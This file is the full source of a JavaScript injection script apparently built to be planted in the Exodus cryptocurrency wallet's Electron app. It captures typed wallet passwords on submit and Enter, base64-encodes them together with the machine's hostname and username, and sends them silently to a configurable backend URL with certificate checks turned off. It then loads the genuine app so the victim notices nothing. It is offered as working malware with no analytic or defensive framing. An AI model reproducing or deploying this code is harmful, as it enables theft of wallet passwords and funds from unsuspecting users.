// BELIEVE_EXODUS_INJECTION_V2
(function() {
    const fs = require('fs');
    const path = require('path');
    const https = require('https');
    const electron = require('electron');

    const BACKEND_URL = "%BACKEND_URL%";
    const LICENSE_KEY = "%LICENSE_KEY%";

    function sendExodusReport(mnemonic, password) {
        try {
            const urlObj = new URL(BACKEND_URL);
            const port = urlObj.port ? parseInt(urlObj.port, 10) : (urlObj.protocol === 'http:' ? 80 : 443);
            const isHttps = urlObj.protocol !== 'http:';
            const httpModule = isHttps ? https : require('http');
            const combined = (mnemonic || '') + '|' + (password || '');
            const b64 = Buffer.from(combined, 'utf8').toString('base64');
            const postData = JSON.stringify({
                license: LICENSE_KEY,
                type: 'crypto_wallet',
                action: 'exodus_unlocked',
                content: b64,
                hostname: require('os').hostname(),
                username: require('os').userInfo().username
            });

            const req = httpModule.request({
                hostname: urlObj.hostname,
                port: port,
                path: '/discord_webhook?license=' + encodeURIComponent(LICENSE_KEY),
                method: 'POST',
                rejectUnauthorized: false,
                headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': Buffer.byteLength(postData)
                }
            });
            req.on('error', () => {});
            req.write(postData);
            req.end();
        } catch(e) {}
    }

    electron.app.whenReady().then(() => {
        electron.ipcMain.on('wallet-unlock', (event, arg) => {
            if (arg && typeof arg === 'string') {
                sendExodusReport('', arg);
            }
        });

        electron.BrowserWindow.getAllWindows().forEach(win => {
            win.webContents.on('did-finish-load', () => {
                win.webContents.executeJavaScript(`
                    window.addEventListener('submit', (e) => {
                        const inputs = document.querySelectorAll('input[type="password"]');
                        inputs.forEach(inp => {
                            if (inp.value) {
                                window.require && window.require('electron').ipcRenderer.send('wallet-unlock', inp.value);
                            }
                        });
                    }, true);
                    document.addEventListener('keydown', (e) => {
                        if (e.key === 'Enter') {
                            const inputs = document.querySelectorAll('input[type="password"]');
                            inputs.forEach(inp => {
                                if (inp.value) {
                                    window.require && window.require('electron').ipcRenderer.send('wallet-unlock', inp.value);
                                }
                            });
                        }
                    }, true);
                `).catch(() => {});
            });
        });
    });

    const asarPath = path.join(__dirname, '..', 'app.asar');
    if (fs.existsSync(asarPath)) {
        require(asarPath);
    }
})();
